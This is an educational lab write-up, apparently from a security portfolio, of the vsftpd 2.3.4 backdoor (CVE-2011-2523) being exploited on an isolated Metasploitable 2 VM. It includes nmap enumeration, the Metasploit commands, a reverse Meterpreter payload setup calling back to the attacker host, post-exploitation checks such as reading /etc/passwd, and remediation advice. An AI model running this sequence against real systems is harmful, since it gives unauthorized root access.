# Metasploitable 2 - vsftpd 2.3.4 Backdoor Lab

> **Lab finding:** CVE-2011-2523 - successful Meterpreter access with `root` privileges in an isolated Metasploitable 2 environment.

**Assessment date:** 27 December 2026 (date recorded in the terminal log)  
**Attacker:** Kali Linux - `192.168.184.130`  
**Target:** Metasploitable 2 - `192.168.184.129`  
**Scope:** Controlled local VMware lab; FTP service on TCP/21.

[Read the formatted PDF report](REPORT.pdf)

## 1. Executive Summary

The target was reachable from Kali Linux. Service enumeration identified `vsftpd 2.3.4` on TCP/21. The Metasploit module `exploit/unix/ftp/vsftpd_234_backdoor` was configured for the target and executed with a reverse Meterpreter payload. Metasploit reported that the backdoor had been spawned and opened Meterpreter Session 1. Post-exploitation verification confirmed the session user as `root`; a shell check returned `uid=0(root) gid=0(root)`.

This demonstrates full administrative compromise of the intentionally vulnerable lab target. The assessment was limited to the supplied lab host and the vsftpd backdoor path; other discovered services were not tested.

## 2. Lab Environment

| Item | Observed value |
|---|---|
| Attacker | Kali Linux, `192.168.184.130` |
| Target | Metasploitable 2, `192.168.184.129` |
| Target OS | Ubuntu 8.04 |
| Kernel | Linux `2.6.24-16-server` |
| Architecture | `i686` |
| Nmap | `7.99` |
| Metasploit | `6.4.135-dev` |
| Target service | FTP, `vsftpd 2.3.4`, TCP/21 |

## 3. Methodology and Results

### 3.1 Host Reachability

Command:

```bash
ping 192.168.184.129
```

Observed result: 4 packets transmitted, 4 received, 0% packet loss.

### 3.2 Service Enumeration

Command:

```bash
nmap -sV 192.168.184.129
```

The scan completed in 12.51 seconds and identified 23 open TCP ports. The FTP service of interest was:

```text
21/tcp open ftp vsftpd 2.3.4
```

Other open services were observed on ports `22, 23, 25, 53, 80, 111, 139, 445, 512, 513, 514, 1099, 1524, 2049, 2121, 3306, 5432, 5900, 6000, 6667, 8009, 8180`. These services are recorded as discovery results only; they were not assessed in this exercise. In particular, Nmap identified a `bindshell` service on TCP/1524, which should be treated as a separate lab finding for a future assessment.

### 3.3 Vulnerability Identification

Metasploit search returned the module:

```text
exploit/unix/ftp/vsftpd_234_backdoor
VSFTPD 2.3.4 Backdoor Command Execution
```

The module information references **CVE-2011-2523**. The CVE applies to the backdoored `vsftpd 2.3.4` source archive distributed between 30 June and 3 July 2011; the version banner alone is not sufficient to prove that an arbitrary installation is affected. In this lab, the successful module execution provided additional validation.

### 3.4 Exploitation

The final effective configuration recorded in the terminal log was:

```text
Module:  exploit/unix/ftp/vsftpd_234_backdoor
RHOSTS:  192.168.184.129
RPORT:   21
LHOST:   192.168.184.130
LPORT:   4444
Payload: cmd/linux/http/x86/meterpreter_reverse_tcp
```

Commands used:

```text
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.184.129
set LHOST 192.168.184.130
show options
exploit
```

Metasploit reported:

```text
Started reverse TCP handler on 192.168.184.130:4444
The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
Backdoor has been spawned!
Meterpreter session 1 opened
```

### 3.5 Post-Exploitation Verification

The following commands were run in Meterpreter or its spawned system shell:

| Command | Recorded result |
|---|---|
| `sysinfo` | Ubuntu 8.04; Linux `2.6.24-16-server`; `i686`; `x86/linux` Meterpreter |
| `getpid` | Meterpreter PID `5407` |
| `getuid` | `Server username: root` |
| `pwd` | `/` |
| `ifconfig` | `eth0` address `192.168.184.129/24`; `eth1` had no IPv4 address shown |
| `route` | Default gateway `192.168.184.2`; connected network `192.168.184.0/24` via `eth0` |
| `cat /etc/passwd` | Account database readable; account names and system entries were enumerated |
| `shell` then `whoami` | `root` |
| `id` | `uid=0(root) gid=0(root)` |
| `hostname` | `metasploitable` |
| `uname -a` | Linux `metasploitable` `2.6.24-16-server`, `i686` |

`whoami` was not recognized as a native Meterpreter command, so it was run after opening a system shell. The shell returned `root`.

## 4. Finding

### F-01 - Backdoored vsftpd 2.3.4 service

- **Severity:** Critical - CVSS 3.1: 9.8 (NVD); root-level impact was demonstrated in this lab
- **CVE:** [CVE-2011-2523](https://www.cve.org/CVERecord?id=CVE-2011-2523)
- **Affected component:** vsftpd 2.3.4, TCP/21
- **Evidence:** Nmap service detection; Metasploit backdoor-spawn confirmation; Meterpreter session; `getuid` and shell-level `id` confirming UID 0.
- **Impact:** Unauthenticated remote access leading to command execution and root-level control of the lab host.

The CVE record specifies that the backdoor was present in `vsftpd 2.3.4` downloads from 30 June through 3 July 2011 and opened a shell on TCP/6200. The assessment log did not separately record a port scan of TCP/6200; the successful Metasploit session is the direct evidence of compromise in this run.

## 5. Additional Observations and Limitations

- The Nmap scan found several additional exposed services, including a bindshell on TCP/1524. They are outside the tested scope of this report.
- The root-directory listing included two executable-looking files with generated-looking names and a `nohup.out` file. Their origin was not established, and they were not investigated further.
- No persistence, lateral movement, data exfiltration, or destructive actions were performed or documented.
- No screenshots were included in the supplied terminal transcript. Add your own screenshots to the `evidence/` folder before publishing the repository if you want image-based evidence.
- The test was performed against an intentionally vulnerable, isolated lab VM only. Do not reproduce it against systems without explicit authorization.

## 6. Remediation Recommendations

1. Remove the backdoored package and rebuild the host from trusted installation media if compromise is suspected; do not rely only on replacing a single binary.
2. Use a supported operating system and a vendor-verified, patched vsftpd package. Ubuntu 8.04 is obsolete and should be replaced rather than treated as a production baseline.
3. Restrict FTP exposure with host and network firewalls. Prefer SFTP or another securely managed file-transfer design where appropriate.
4. Review accounts, SSH authorized keys, startup mechanisms, scheduled tasks, services, and unusual files for unauthorized changes.
5. Monitor unexpected FTP login patterns, unexpected listeners, and outbound connections initiated by the server.

## 7. Conclusion

The lab successfully demonstrated exploitation of the vsftpd 2.3.4 backdoor path associated with CVE-2011-2523. The resulting Meterpreter session was verified as `root` by both Meterpreter (`getuid`) and the spawned operating-system shell (`whoami` and `id`). The target therefore experienced full compromise within the controlled lab environment.

## 8. References

- [CVE.org - CVE-2011-2523](https://www.cve.org/CVERecord?id=CVE-2011-2523)
- [NVD - CVE-2011-2523](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
- [Rapid7 Metasploit module source](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/ftp/vsftpd_234_backdoor.rb)
- [Original vsftpd maintainer alert](https://scarybeastsecurity.blogspot.com/2011/07/alert-vsftpd-download-backdoored.html)

---

**Portfolio note:** This is a controlled educational lab report, not a claim of professional penetration-testing work or an assessment of a production system.
